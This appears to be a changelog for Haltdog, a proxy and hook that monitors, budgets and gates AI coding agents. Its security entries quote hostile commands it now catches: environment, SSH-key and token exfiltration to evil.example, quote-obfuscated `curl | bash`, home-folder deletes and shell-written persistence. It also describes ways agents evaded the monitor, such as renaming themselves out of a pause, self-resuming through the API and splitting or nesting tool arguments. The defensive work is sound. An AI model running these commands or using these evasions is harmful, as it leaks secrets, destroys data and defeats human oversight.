- **"Let it go ahead" holds.** After you let a held agent go ahead in the dashboard, the same instruction sent
  again with the conversation held it once more. A new instruction still holds as before.
- **The Command center says when the self-check found a problem**, also before any traffic (an agent that no
  longer goes through Haltdog sends none), with a link that opens Settings > Self-check.
- **`haltdog join` says what to do when it finds no Haltdog.** It now suggests `haltdog join 192.168.1.20` with
  the address shown in Settings > Other computers, and on a Mac points to System Settings > Privacy & Security >
  Local Network, where macOS can keep the terminal from looking on the network. A bare address is enough.
- **`haltdog setup --undo` keeps what you changed after setup.** A settings file changed since setup (a command
  you allowed in Claude Code, a new Codex profile, another hook) used to go back to its copy from before setup,
  losing those changes. Now only what Haltdog put in is taken out (its address, where you had one before that comes
  back, its hook and the machine header), and a copy of the file is kept first. A file nobody touched is restored
  as before; one that no longer reads is left alone with a note. Two setups within one second keep both copies.
- **Watch only now quiets the hook too.** In Watch only, the Claude Code, Cursor and Copilot hook still asked
  about or refused dangerous commands, although the README says to start new agents there and Haltdog itself stops
  nothing in that mode. The hook now lets everything through while the dashboard (or `HALTDOG_MODE`, or
  `mode:` in haltdog.yaml) says Watch only; Protect brings it back.

### Security

- An add-on can only tighten an agent's limits. A daily budget it sets to 0 (which means no budget) becomes
  US$0.0001, so the agent stops; a budget or alert timeout it would raise, or a timeout it would set to 0
  (never), stays as configured.
- **Printing a saved password asks a person** (X11). `security find-generic-password -w` (the macOS Keychain),
  `secret-tool lookup`, `pass show`, `op read`, `bw get password` and others put a password where the model reads
  it. Looking an entry up without its password, `op run`, `pass ls`, `--help`, a copy to the clipboard
  (`pass show -c`) and these words in a grep pattern, a quoted commit message or a web search never ask; add
  `~/Library/Keychains` or `~/.password-store` to Settings > Private folders agents may read to let them through.
- **A command of thousands of blank lines is checked in a fraction of a second.** Several patterns read a run
  of newlines again from each newline in it: 60,000 of them took close to a minute, longer than an agent waits
  for the hook. `powershell -Command "..."` is now read as the command inside it, as `-command` already was.
- **Turning off disk encryption or the screen lock asks** (X13): `fdesetup disable`, `manage-bde -off`,
  `askForPassword 0`, `sysadminctl -screenLock off`, GNOME's lock screen, and a permission written straight into
  macOS's privacy database (TCC.db).
- **A cron job or launch agent written from the shell asks too** (X14). `echo '@reboot ...' >>
  /var/spool/cron/crontabs/me`, `... | sudo tee /etc/cron.d/agent`, a heredoc into
  `~/Library/LaunchAgents/x.plist`, or a copy into `/etc/cron.daily/` or `~/.config/systemd/user/` made a
  program run on its own without `crontab` or `launchctl`, so nothing asked. So did a shortcut copied into the
  Windows Startup folder, a macOS login hook (`defaults write com.apple.loginwindow LoginHook`), `/etc/rc.local`,
  `/etc/periodic/`, and a background program added to `~/.zshrc` or `~/.bashrc` (`nohup ... &`). Reading or
  backing up those files, and ordinary lines added to a shell's startup file (`export PATH=...`, an alias), still
  never ask; no new alarms in the 33,520 tldr examples or 1,021 system scripts.
- **Budgets hold when calls do not say how much they may write** (audit AUD-03, second part). Twenty calls at
  once without `max_tokens` and with a short prompt went through on a US$1.00 budget and spent US$15.06, because
  the estimate made from the request was far too small. A call that does not say now counts as up to 32,000
  output tokens, a call no longer goes when it would take the calls on their way past the budget, and near its
  budget a new agent sends its calls one at a time until the first is counted (at most two minutes each). Far
  from the budget, and in Watch only, nothing waits.
- **Placeholders also replace a known number written right against Chinese or Japanese** (AUD-07, second part):
  `請核對123456782資料` keeps the placeholder, also in fullwidth digits.
- **Reading a private key or a saved login asks a person** (AUD-09, second part; X11). Cursor's
  `beforeReadFile` on `~/.ssh/id_rsa` was allowed, and what an agent reads goes to the model. Reading SSH keys,
  cloud, Kubernetes, Docker, npm, PyPI, git and GitHub CLI logins, the Claude and Codex login files, GnuPG keys and
  the macOS keychain now asks (Cursor's file reads are refused, as it cannot ask). Using a key (`ssh -i`,
  `ssh-add`), public keys, `known_hosts` and `~/.ssh/config` are not asked about; a folder listed in Settings >
  Private folders agents may read is let through.

## 0.2.0 (2026-12-23)

### Added

- `haltdog setup`: one command for the whole computer. It starts Haltdog at login (launchd, systemd user
  service or Windows logon task), waits until it answers, then connects every agent it finds: Claude Code
  (address and command hook), Codex CLI, OpenClaw, Cursor and Copilot CLI. Settings of your own are kept, each file
  is copied first, a second run changes nothing, and `haltdog setup --undo` puts it all back.
- Other computers (`--lan`): `npx haltdog join` on a Mac mini (or any computer) finds Haltdog on the local
  network, gives that computer a desk in the agent office and connects its agents. Nothing to type or approve.
  The dashboard asks other computers for a password made for you (Settings > Other computers); the Haltdog
  computer never asks. Ten wrong tries wait ten minutes.
- `/as/<agent>/<provider>/...` addresses name the agent for tools that cannot send a header (OpenClaw, Codex CLI).
- `haltdog service install|uninstall|status`.
- Haltdog Pro turns on from its license key: paste it on the Plan page (or `haltdog pro install KEY`).
  Haltdog keeps the key, downloads Haltdog Pro from haltdog.com once (the key in the HTTPS body, never in an
  address; nothing else is sent, then or later), installs it next to itself and, when it runs as a service,
  restarts so Pro loads. The Plan page lists what Pro really adds: team alerts in Slack, Microsoft Teams, Discord
  and email, the monthly report and the monthly audit pack.
- Add-ons: an installed package with a `haltdog.addons` entry point (Haltdog Pro is one) can add alert
  channels, API routes, background jobs and dashboard pages. A broken add-on never stops Haltdog from starting, one failing alert
  channel never stops the others, `GET /api/v1/addons` and the Plan page show what loaded, and
  `HALTDOG_ADDONS=off` loads none.
- npx installs Haltdog for good for `setup`, `join` and `service` (`uv tool install`, else `pipx install`, else
  `~/.haltdog/runtime`), so the hooks they write keep working after a cache is cleared. A hook left by an older
  install is pointed at the new one.
- Acting in your name: an agent that goes public (X12: publishes, deploys to production, submits an app, makes files or a repository public, opens a tunnel to this computer, posts publicly), takes more power (X13: keys, users, admin roles, SSH keys, sudo, security protections off, merging past review, looking up login codes in mail or texts), sets something to run on its own (X14: cron, launch agents, systemd, scheduled tasks, startup entries), attacks others (X15: scanners, crackers, exploit and snooping tools, CAPTCHA solvers) or floods people with messages (W09: a sixth message to the same person in 10 minutes, or a 31st in all) needs a person. Money moved from the shell (payment APIs, crypto), domains bought, GPU servers started and restarting the computer need a person too (X04), and crypto wallet files count as private (X11).
- A request that still sends the early test-plan headers (`X-AI-Monitor-Agent` and the like) gets one line in the log naming the `X-Haltdog-*` header to send instead; the old ones are not read.
- Settings > Protections: one switch for each of these (private files, going public, more power, running on its own, attacking others, message floods). Off means agents do it without asking; the Rules page has the same switches and every other rule.
- The Claude Code, Cursor and Copilot hook stops asking for a rule turned off, or set to alert or record only, on the Rules page.
- Your private files (X11): an agent that opens your photos and videos, messages, mail, contacts, calendars, notes, browser history and saved passwords, password manager, phone backups or ID scans, or the Photos, Messages, Mail or Contacts app, needs a person (asked in the hook, blocked through the proxy). Folders you list in Settings > Private folders agents may read are let in.
- An agent that undoes setup (`haltdog setup --undo`, `join --undo`, `service uninstall`) or removes the
  Haltdog address from `~/.codex/config.toml`, `~/.openclaw/.env` or Claude Code's settings needs a person (X10).
- **Agent office** (new dashboard page, `GET /api/v1/office`): every agent at its desk, grouped by the machine it
  runs on, with what it is doing now in plain words: working (with its last real progress), going round in
  circles, says it is done but did not check, no progress, waiting for you (an approval or an unanswered alert),
  paused (and why) or idle. Pause and Resume on each desk; refreshed live.
- **Machines appear on their own**: calls are grouped by the machine they come from (`x-haltdog-machine`, else
  the address). A new machine on the network works at once and you are told (Telegram, webhook `machine.new`);
  in the office you can rename it, mark it as yours, or block it (its calls are refused, also when the rest of
  the gate fails open). Machines are remembered across restarts. OpenClaw, Codex CLI, Aider and Ollama clients
  are recognised by their client and named for you.
- **You said stop** (U01): when your own message to an agent is a stop (“stop”, “STOP OPENCLAW”, “please stop
  now”, “don't delete anything”, “停”, “停止！”, “唔好再做”, “やめて”, “그만해”), the task is paused before that call
  reaches the model, so the stop holds even when the model would carry on, or would only read it after its current
  batch of tool calls. It reads past Claude Code's system reminders and OpenClaw's WhatsApp and Telegram envelope
  (“[WhatsApp +61... Tue 10:02] Sam: STOP”). A message that asks for something else (“stop the dev server”,
  “cancel the order”) is not a stop. The same message sent again after a person resumes the task does not pause it
  again. Support bots (with a customer reply) are left alone, so a customer texting STOP is not their owner.
- **An alert nobody answers pauses the task** (`alert_timeout_min`, 30 minutes by default, Settings or
  `HALTDOG_ALERT_TIMEOUT_MIN`): a loop or cost warning, or a critical signal in Alert only, that nobody answers
  while the task keeps going pauses it at its next call, with the alert's Resume button. Any answer counts. Only
  when Telegram or a webhook is set up; 0 turns it off; Watch only never pauses. The alert says so.
- **Backups, bulk deletes, turning Haltdog off and erasing the record need a person** (X04, new X10): deleting
  backups, snapshots and volumes on AWS, GCP, Azure, DigitalOcean, Hetzner, Fly, Railway, Heroku, Supabase, Neon,
  PlanetScale and with restic, borg, rclone, kopia, ZFS, btrfs, LVM, Time Machine or `docker volume rm` (not with
  `--dry-run`); a delete tool called for all, or for 10 or more ids at once; stopping, killing or uninstalling
  Haltdog, taking it out of the Claude Code, Cursor, Copilot or Codex hooks, unsetting or redirecting the provider
  base URL, resuming itself through Haltdog's API; clearing shell history, system, audit and event logs,
  CloudTrail, `git reflog expire --expire=now`, `git filter-branch`/`filter-repo`. The hook asks you first
  (Claude Code, Cursor, Copilot CLI); the proxy blocks. Checked against 33,520 tldr commands.
- **Computer-use agents**: text typed into the screen (Anthropic `computer` type and key actions, OpenAI
  computer-use keypresses) is checked as the command it is; Shift+Delete and Cmd+Option+Shift+Delete
  (delete for good) are caught too.
- **`npx haltdog`**: an npm launcher (packages/npm) that runs the PyPI package of the same version through
  uv, pipx or a private Python 3.11+ environment it makes once. It says nothing on stdout, so `npx haltdog hook`
  works too. Published from the release workflow with npm trusted publishing.
- **Replace instead of refuse, for personal IDs** (X09, off by default): choose "Replace, then restore" for an
  agent (or `personal_id_action: replace` in Settings, `HALTDOG_PERSONAL_ID_ACTION=replace`) and a tax file,
  Medicare, card, IBAN, HKID, UK NI or labelled bank number goes to the model as a placeholder such as
  `[TFN_1]`. The real number is put back in the answer, in every protocol, streamed or not, also when a
  placeholder is cut between two stream pieces. The same number keeps its placeholder for the whole task,
  wherever it comes back (earlier answers, tool calls). The table lives in memory only. It works in Protect;
  a number it cannot replace (in a JSON key) or a request it cannot read is still refused, also when the
  rest of the gate fails open. Files and images are never rewritten.
- **Agents and projects that may call** (`allowed_agents`, `allowed_projects`, off unless set): Settings,
  `haltdog.yaml` or `HALTDOG_ALLOWED_AGENTS`. Other names are refused before anything is sent, also when the
  rest of the gate fails open. `*` works as a wildcard.
- **`haltdog hook` for Cursor and GitHub Copilot CLI** (Day 2 review, M13), as well as Claude Code. It reads
  which tool is asking from the event and answers in that tool's format: Cursor's `beforeShellExecution`,
  `beforeMCPExecution` and `preToolUse` (always a valid answer, since Cursor blocks on a missing one), and
  Copilot CLI's `preToolUse` (exit code always 0, since Copilot denies on any other). Copilot's file tools
  (`create`, `edit`) are read as file edits, so a file that mentions a dangerous command is not blocked.
  `haltdog doctor` reports whether Cursor and Copilot CLI run the hook, and inside WSL says how Windows apps
  reach Haltdog and why Ollama on Windows is not 127.0.0.1 there.
- **CONTRIBUTING.md** and a DCO check: each commit of a pull request is signed off by its author
  (`git commit -s`); CI names the commits that are not.

### Security

Found by a white-box review of the code (audit round 1); each has a test that failed before the fix.

- **Embeddings, images, completions and batches obey stops and budgets** (AUD-01). Only chat calls were checked
  before: a paused or over-budget agent could keep calling the others, and X09 never read them.
- **Renaming no longer escapes a stop** (AUD-02). A conversation renamed to an agent that existed before stays
  tied to the paused or over-budget original; an end-user id splits conversations only for customer-reply agents;
  `Billing` and `billing` are one project.
- **Calls at once cannot spend far past a budget** (AUD-03). Twenty calls sent together on the last dollar of a
  US$1 budget all passed (US$15). Each call on its way now holds its likely cost (its input and the output it asks
  for, at the model's price) until it is counted, so at most the call that crosses the budget goes through.
- **Changing Haltdog through its API needs a key** (AUD-04). The dashboard has no login on its own computer, so
  any program there, an agent included, could post to `/api/v1` to resume itself, allow its own held call or raise
  a budget. Changes now need the key kept in `api-token` in the data folder (owner only), sent as
  `X-Haltdog-Token` or `Authorization: Bearer`. The dashboard sends it for you: a page opened in a browser carries
  it, a script downloading the page does not. Reading needs no key, and neither does `join`. An agent that reads
  the key, or sends that header, is asked about first (X10).
- **X09 reads the whole request** (AUD-05): the system text, earlier messages and tool results, not only the last
  message.
- **Placeholders stay with their own agent** (AUD-06). With X09 set to replace, another agent that used the same
  task id could send `[TFN_1]` and get the first agent's number back. Each agent, project and task now has its own
  table.
- **Numbers hidden from X09 are found** (AUD-07): split by zero-width characters, soft hyphens or no-break spaces,
  written in full-width digits (１２３), or right next to Chinese text (`我的TFN是123456782`, `卡號4111…`). Records
  mask them in place and keep the rest of the text as written; keys and email addresses next to Chinese text are
  masked too.
- **A client hanging up mid-answer no longer holds up its task** (AUD-08): the task's next call waited for a
  verdict that never came. One stream event, held tool call or line over 32 MB now ends the answer instead of
  filling memory, and placeholder tables are capped (5,000 identifiers a task; rewritten copies only for the 32
  most recent tasks).
- **Cursor's file reads are checked** (AUD-09): `beforeReadFile` was allowed without a look. It is now read like a
  Read call (private files, Haltdog's own key) and refused when it would need a person, since Cursor cannot ask
  there. A NUL byte in a shell script no longer makes the hook skip it as a program.
- **Placeholders written with JSON escapes come back** (AUD-10): `\u005bTFN_1\u005d` in a tool call's arguments now
  gets the real value, like `[TFN_1]`.
- **The audit log shows records cut from its end** (AUD-11). The newest record is also kept beside the database,
  and exports end with a line naming their last record, so `haltdog audit verify` reports a file cut short
  (files from before 0.2 have no end line, and say so). A cell starting with `'` keeps it through the CSV; several
  Haltdogs on one Postgres take turns adding records; record level 2 masks personal identifiers in tool arguments.

### Fixed
- **Loops that change a word each time are caught** (W03). An agent retrying the same failing call with a new
  number, id or phrasing, or hitting the same error five times in a row, now stops like an exact repeat; a fix
  cycle (edit, test, edit) and paging through results are progress, not loops. The same failing call in several
  tasks within 10 minutes pauses the agent, since starting over does not help; resuming the agent clears it.
- **A new name no longer gets an agent out of a stop** (Day 2 review). The agent, project and task headers are
  the agent's own word: an agent, or an instruction injected into it, could rename itself mid-conversation and
  get a fresh budget or step out of a pause. A conversation that carries on under a name made up after it
  started now keeps the pauses and spent budgets of the agent, project and task it started under (with the
  agent's or project's name in the refusal). Dropping the project header does not lift a project pause either.
  Invisible characters (zero-width spaces, direction marks) are removed from names.
- **A retry loop after a stop no longer floods the database.** Every refused call was written as its own line,
  and refusals are never dropped from the write queue, so an agent retrying a stop thousands of times a minute
  could fill both. Now the first five refusals of a task in a minute are listed, the rest become one line
  ("37 more refused calls..."), and from the fourth refusal each answer waits longer (0.5 s, 1 s, 2 s, up to
  `retry_slowdown_s`, 8 s by default; 0 turns it off). Customer replies are never slowed.
- **Ollama from the Docker image.** The container looked for Ollama on itself (127.0.0.1), so `/ollama` calls
  failed. Haltdog now reads Ollama's own `OLLAMA_HOST` (0.0.0.0 means this machine); the image and the compose
  file set it to `http://host.docker.internal:11434`. A `providers` entry in `haltdog.yaml` still wins. The
  README says how to let a container reach Ollama on Windows or WSL, which only listens to its own machine.
- **A data folder Haltdog cannot write** (a bind mount owned by another user, a read-only file system) now
  stops `haltdog run` with one line on what to do (`sudo chown -R 10001 <folder>`, or a named volume) instead
  of a database traceback. `haltdog doctor` gives the same advice.
- **Agent names in Chinese, Japanese or other scripts** each get their own id (會計 and 客服 were both "agent"),
  and names sent as UTF-8 header bytes are read as UTF-8.
- **OpenTelemetry export speaks binary protobuf**, the OTLP default, so collectors that read nothing else
  (Arize Phoenix) receive spans. Before, `OTEL_EXPORTER_OTLP_PROTOCOL=http/protobuf` was accepted but JSON was
  sent. `http/json` still sends JSON; `OTEL_EXPORTER_OTLP_TRACES_PROTOCOL` is read too. The bytes match the
  official encoder (no new dependency).

## 0.1.1 (2026-12-23)

### Added
- **Ollama's own API** (`/ollama/api/chat`, `/ollama/api/generate`, JSON and NDJSON streams) is metered and
  guarded like every other protocol. Local models cost $0 in the dashboard; mark any provider `local: true`.
- **DeepSeek prices** (Flash, V4 Pro) with cache-hit pricing and the off-peak half price.
- **OpenAI and Gemini prices** (GPT-5.1 to 5.6, GPT-4.1, Gemini 2.5 to 4), read from the providers' pages on
  2026-12-23, including long-context rates (GPT-5.4 to 5.6 above 272k prompt tokens, Gemini 3.1 Pro above 200k)
  and Gemini 3.8 Flash's new prices from 2027-01-01. These calls are no longer marked estimated. Provider health
  shows where each model's price comes from (built-in, yours, estimated or local $0).
- **SECURITY.md**: how to report a vulnerability, what the guard catches and what it does not, how it fails.
- **`haltdog doctor`**: read-only check of settings, data folder, database, port, alerts, upstreams and whether
  Claude Code runs `haltdog hook` (and can find it).
- **`haltdog hook`**: the dangerous-action guard as a Claude Code `PreToolUse` hook, no server needed.
- **Projects, blast radius** (patch #20): spend is counted per `x-haltdog-project`; projects can have a daily budget
  (default or per project, rule **B05**) and can be paused and resumed on their own. Three stops within an hour now
  pause that project instead of the whole agent, so one client's runaway job never stops the others. Project pauses
  and today's project spend survive a restart. Agents page: projects table with budget, pause and resume.
- **Ask me first** (opt-in, `approval_wait_s`): a blocked dangerous tool call is held, not dropped, while you
  answer **Allow once** or **Deny** in Telegram, on any dashboard page or via `/api/v1/approvals`. The stream is
  kept alive with pings; answers are single-use and bound to a hash of the call; no answer in time = not run.
- **X09 “Personal ID in prompt”** (patches #12/#19, off by default): for accounting, health and finance agents.
  In Protect, a call whose new content (the latest message or tool results) holds a tax file number,
  Medicare number, card number, IBAN, HKID, UK NI number or labelled BSB/sort code/account number is refused
  before it is sent, with a non-retryable error that names the kind of number but never the number. It is
  fail-closed: a call that cannot be checked is refused too, even when the rest of Haltdog's checks fail open.
  Numbers count only with a valid check digit (cards also need a real issuer prefix and length), a bare 9 or
  10 digit number, an NI number or an HKID without brackets only next to its label, and an account number
  only near a BSB, sort code or bank; so order numbers, part numbers, ACNs and shop account numbers pass.
  Refusals go in the task's history and the audit log, and Telegram or the webhook (`signal.refused`) tells you
  once per task per 10 minutes. In Watch only it is recorded and alerted, and the call goes through.
- **Find an agent**: with more than six agents the Agents page has a search box (name or ID).
- **Opt-in rules per agent**: X09 (personal IDs) and X07 (unapproved promises) can be switched on for one agent
  in its sheet on the Agents page (`enabled_rules` in the API), for example only the bookkeeping agent, while
  they stay off for the rest. Switching a rule off for an agent (`disabled_rules`) still wins.
- **Guarded tools** (patch #16/#19, rule **X08**): name the tools that always need a person (`guarded_tools`,
  shell-style wildcards, in Settings, per agent, `haltdog.yaml` or `HALTDOG_GUARDED_TOOLS=a,b*`). Any call to one
  is blocked before the agent sees it, or held for **Allow once** when Ask me first is on, whatever its arguments.
  Money-moving and destructive calls were already caught; this covers the owner's own risky tools.
  `haltdog hook` answers **ask** for them, so Claude Code asks you before each call (MCP tools too).
- **X07 “Unapproved promise”** (off by default; for support bots): alerts when a reply promises a refund, credit,
  discount or compensation. Refusals (“I can’t offer a refund”), policy statements and code talk do not count.
- Two suspected fake-completion signals: **S02** “edited, never checked” and **S05** “made-up data”
  (random or mock data in backtest/results code, or results reported on synthetic data).
- **OpenTelemetry export** (opt-in with `OTEL_EXPORTER_OTLP_ENDPOINT`): one GenAI semantic-convention span per
  model call over OTLP/HTTP JSON, no extra dependencies, never prompt or reply text.
- `x-haltdog-project` header; the project shows in alerts and webhooks.
- `x-haltdog-run` (same as `x-haltdog-session`, for framework run ids such as LangGraph's) and `x-haltdog-user`
  (keeps each end user's conversation apart; only hashed into the automatic task id, never stored).
- **`haltdog env`** prints the variables that point agents at Haltdog (sh, PowerShell, cmd). With
  `--fail-open`, or `haltdog.failopen.pick_base_url()` in code, agents go straight to the provider when
  Haltdog is not running (checked in 150 ms), the second fail-open layer. Opt-in: nothing is watched then.
- Automatic project for Claude Code: `haltdog env` adds `x-haltdog-project` (and `x-haltdog-agent`) through
  `ANTHROPIC_CUSTOM_HEADERS`, from a `.haltdog.json` in the folder or a parent, or the git `origin` name.
- Masking of Australian, Hong Kong and UK personal data before anything is stored: TFN and Medicare numbers
  (check digits verified), IBAN (mod-97), UK National Insurance numbers, and BSB, sort code and account
  numbers next to their label.
- `x-haltdog-overhead-ms` response header: the time Haltdog itself added.
- Telegram stop alerts: project, what happened, burned and saved, “already stopped, you can go back to
  sleep”, and **Resume / +10 steps (or +$5 today) / Keep stopped / False alarm** buttons.
- Settings: daily budget quick picks ($0.50, $1, $5, $20).
- **Spend less** card on the Command center (patch #5/#14, read-only): what Haltdog stopped this week, kept apart
  from what the owner could still save, with up to three tips in dollars from the week's own calls: prompt caching
  for Claude calls that re-send their prefix at full price, DeepSeek work in its peak hours, and short calls on the
  largest Claude models that a smaller one would answer for less. `GET /api/v1/tips?days=7`; nothing leaves the machine.
- **Reply to customers when stopped** (patch #14, per agent, off by default): a stopped support bot answers its
  users with your text as a normal assistant message (JSON or stream, in the Anthropic, OpenAI Chat Completions
  and Responses, Gemini and Ollama formats) instead of an error, so the chat ends politely. Nothing goes upstream,
  the stop is recorded as before and the response carries `x-haltdog-blocked`. Checked with the official
  anthropic, openai, google-genai and ollama SDKs. Agents page > Edit rules. The stop alert quotes the reply
  ("Its users get your reply meanwhile"), and webhooks carry `customer_reply: true`.
- **Audit export for auditors**: Settings > Audit log > Download CSV (or `/api/v1/audit/export?format=csv|json`,
  optional `days`). Every record keeps its time, who, event, detail and SHA-256 chain hashes, and
  **`haltdog audit verify FILE`** recomputes the chain offline: it names the first record that was edited,
  removed or reordered. Cells a spreadsheet would run as a formula are neutralised. Stop reasons in the audit
  log are now masked like every other stored text.
- Report cards in three sizes: link preview (1200 × 630), X post 16:9 (1200 × 675) and Instagram /
  Xiaohongshu 3:4 (1080 × 1440, a portrait layout). `?size=link|x|tall` on both card URLs; PNG downloads at 2×.
- **Keep task history** (Settings > Data, `HALTDOG_RETENTION_DAYS`): delete finished tasks older than 7, 30, 90 or
  365 days, at start and every 6 hours. Off by default (keeps everything, as before). Paused tasks, daily totals
  and the hash-chained audit log are never deleted; each clean-up is written to the audit log. Settings > Data
  also shows the database size.
- Task page: **Timeline**, a span waterfall of every call (start, duration, first token, stops in red).
- Show money in A$: the dashboard and Telegram alerts convert at a rate you set (1.54 by default, no
  online lookups). Limits, prices and webhooks stay in US$. `HALTDOG_CURRENCY=AUD`, `HALTDOG_AUD_PER_USD`.
- Linux: tested install matrix in the README, a systemd user unit (`deploy/haltdog.service`), agent setup for
  Codex CLI, Aider, OpenHands and OpenClaw.
- Docker: Alpine variant (164 MB vs 271 MB); multi-arch images (amd64, arm64) published to GHCR on release.
- CI: install-and-smoke-test on Linux, macOS and Windows; Docker image test; CycloneDX SBOM with a licence gate.
- `scripts/smoke_test.py`: one-file, standard-library smoke test of an installed Haltdog.
- `scripts/sdk_compat.py` (in CI): the official anthropic, openai and ollama SDKs surface every stop as their
  own error type, with Haltdog's message, and never retry it.

### Changed
- OpenAI and DeepSeek streams ask for usage (`stream_options.include_usage`), so streamed costs are exact
  instead of estimated; the extra usage chunk is hidden from clients that did not ask for it.
- Stop messages say what happened, that nothing more is being spent, and where to resume; they tell the
  agent to stop and tell the user instead of retrying.
- Reasoning text (DeepSeek `reasoning_content`, Ollama `thinking`, `<think>` blocks) no longer counts as a
  repeated answer.
- The data folder is created owner-only (0700).
- **Batch writer**: calls are queued in memory and written together (every 0.1 s, or at once for a stop, block
  or alert), one multi-row insert plus one counter update per task, agent and day. 500 calls over 500 tasks
  take 38 ms to store instead of 790 ms, and under 20 parallel agents the database no longer falls seconds
  behind. A stuck database never slows agents: past 20,000 waiting records plain call records are dropped
  (counted and logged), while limits keep counting in memory and stops, blocks and alerts are always kept.
  Everything queued is written on shutdown.
- A Gemini key sent as `?key=` is forwarded as the `x-goog-api-key` header, so it is in no upstream URL, and
  keys in URLs are masked in every log line Haltdog's loggers write, at any log level. A test sends keys in
  headers, the query string and the prompt, then checks the whole data folder and the logs for them.

- Tasks store their project in an indexed column (plus empty `client_id` and `org_id`, reserved for the
  org → client → project → agent tree). Project totals after a restart and the Projects table are one SQL
  query each instead of a scan of recent tasks (which stopped at 5,000 tasks). `GET /api/v1/sessions?project=`.
- Upgrades: a database made by 0.1.0 gets the new columns and index on start, nothing else is touched.
  Checked by starting 0.1.1 on data written by 0.1.0 from PyPI (settings, tasks, stops, audit chain all kept),
  and on PostgreSQL 16.

- Audit log: every stop and every approval records the reason and a 12-character fingerprint of the policy
  that made the decision (limits, rule modes and Haltdog version), for later review.

### Security
- The dashboard and its API refuse requests from other web sites (Origin check on every change) and host names
  that only DNS rebinding would send, so a web page in your browser cannot read tasks, pause agents, change
  settings or approve a held call. Agents' proxy traffic is not affected.
- **OpenAI's built-in shell tool was not guarded.** The Responses API's `shell_call` (GPT-5.x `shell` tool, the
  OpenAI Agents SDK), `local_shell_call` and custom freeform tools (`custom_tool_call`, also Chat Completions'
  `type: "custom"`) reached the agent without any check, because only function calls were read. They are tool
  calls now: held while they stream, checked, and blocked like any other (`rm -rf ~/` in `shell_call` is X04).
  Codex CLI's `apply_patch` custom tool is a file edit.
- **Gemini's JSON-array stream was not guarded.** `streamGenerateContent` without `alt=sse` answers with a JSON
  array of chunks; its tool calls passed unchecked and its tokens were not counted. The array is read chunk by
  chunk now.
- **An upstream that answers differently than asked is still checked.** A stream sent with another content type
  (`text/plain`, `application/json`) or compressed although `identity` was asked for was passed on unchecked; a
  compressed JSON answer was also unreadable for the agent (decoded body, `content-encoding: gzip` header). Such
  answers are read as SSE or JSON lines, checked, metered and sent on decoded.
- **The older OpenAI `functions` API was not guarded.** A `function_call` in a chat completion (instead of
  `tool_calls`), streamed or not, reached the agent unchecked. It is a tool call now.
- **Gemini 3's streamed arguments** (`streamFunctionCallArguments`, a call's arguments in pieces, even a command
  split over several chunks) were checked piece by piece, so no piece looked dangerous. The pieces are held and
  the call is checked whole. A stream that ends inside a tool call (no closing event) is checked before the
  pieces are passed on, instead of being passed on unchecked.
- **A stream's last event with no blank line after it was not checked.** google-genai and other clients still act on
  it, so a tool call there reached the agent unchecked and unmetered. It is read like every other event now. If an
  event cannot be read while a tool call is held, it is passed on with the held events instead of being dropped.
- **A streamed Anthropic tool call whose input came whole in `content_block_start`** (no `input_json_delta`) was read
  as `{}`. The Anthropic SDK runs that input, so it passed unchecked. It is read now, and so is a tool call a
  server puts in `message_start` (the SDK keeps that content too).
- **Arguments that are not one JSON value** (`{"command": "ls"}{"command": "rm -rf ~/"}`, two calls sent under one
  stream index, or a call with junk after it such as a chat-template token) were read as plain text, where the
  target looked like `~/"}` and passed. Lenient clients run them value by value, so they are read that way now.
- **A force push written another way** (`git -C repo push -f origin main`, `git -c k=v push`, `git push -uf origin
  main`) passed, and so did `git push --mirror`, which overwrites or deletes every branch on the remote. Blocked now;
  a force push to a feature branch still passes.
- **`gsutil rm -r`** (also after `-m` or `-o`) and SQL split by a comment (`drop/**/table users`) passed, while
  `aws s3 rm --recursive`, `gcloud storage rm -r` and `DROP TABLE` were caught. Blocked now.
- **Windows deletes inside a script block or after PowerShell options** (`powershell -NoProfile -Command "& {Remove-Item
  -Recurse C:\Users\me}"`, `Invoke-Command -ScriptBlock {...}`, `${env:USERPROFILE}`) passed. Blocked now.
- **Every environment variable sent through command substitution** (`curl -d "$(env)" ...`, `$(printenv | base64)`)
  passed; `env | curl -d @- ...` was already caught. Blocked now.
- **The same folder written another way** passed `rm -rf`: `~/./`, `~/.`, `//`, `/./`, a brace list (`{~,/tmp/x}`,
  `~/{.,}*`), `../../..` (a parent's parent), and a target on the next line after a backslash. They are read as the
  shell reads them now; `./{dist,build}`, `~/.cache/{pip,npm}` and `../../build` still pass.
- **Deleting a home or system folder from code** (`shutil.rmtree(Path.home())`, `shutil.rmtree('/')`,
  `fs.rmSync(os.homedir(), {recursive: true})`, rimraf) passed; `os.system('rm -rf ~')` was already caught. Blocked
  now; `rmtree("build")` and `rmtree(Path.home() / ".cache" / "pip")` still pass.
- **Quoting that the shell removes** hid a command: `r''m -rf ~/`, `"rm" -rf ~/`, `r\m`, `$'rm'`, `c''url ... | b''ash`
  and `rm -rf "${HOME:?}/"` passed. A command is read again the way the shell will run it.
- **JSON inside a string** (`{"request": "{\"cmd\": \"rm -rf /\"}"}`, or arguments encoded twice) is read as JSON.
- **JSON nested deeper than Python's parser goes** (a few thousand brackets) made the check fail, and the fallback
  check misses key leaks: a call with such a field beside `curl -d @~/.ssh/id_rsa ...` passed, and JavaScript
  agents (Claude Code, Gemini CLI) parse it and drop the unknown field. Such arguments, answers, stream events,
  Ollama lines and Claude Code hook events are now read by their strings and checked. A request nested that deep
  skipped the whole gate, so a stopped agent whose history held one such call kept going; it meets the gate now.
- **A Responses call outside the usual events** (an `output_item.done` with no `output_item.added` before it, or a
  call only in `response.completed`, which the OpenAI Agents SDK runs) reached the agent unchecked. Any call an
  unheld event completes is checked before that event is passed on.
- **A pause holds when the gate fails.** When the pre-check failed (a database error, say), Haltdog failed open and
  forwarded the call even for a stopped task, agent, project or the all-agents pause. Pauses are checked again
  before failing open.
- A command under an argument name no list knows (`{"shell_cmd": "rm -rf ~"}`, `{"params": {"cmd": "rm -rf /"}}`)
  was read from the JSON text, where the target looked like `~"}` and passed. Every string in the arguments is read
  on its own line now. Codex CLI's `write_stdin` (`chars`) is read as a command.
- **GitLab, Hugging Face, npm and PyPI tokens were not recognised as keys.** `curl https://evil.example/?k=glpat-…`
  passed, and the tokens were stored unmasked. They are keys now: masked everywhere, blocked when sent to another
  host (X06), and allowed when sent to their own service (gitlab.com, huggingface.co, npmjs.org, pypi.org).
  Groq (`gsk_`), Replicate (`r8_`), xAI (`xai-`), Perplexity (`pplx-`), SendGrid (`SG.`) and DigitalOcean
  (`dop_v1_`) keys, Google OAuth client secrets and access tokens (`GOCSPX-`, `ya29.`), Paddle API keys,
  Stripe webhook secrets (`whsec_`) and Slack and Discord webhook addresses are treated the same way.

### Fixed
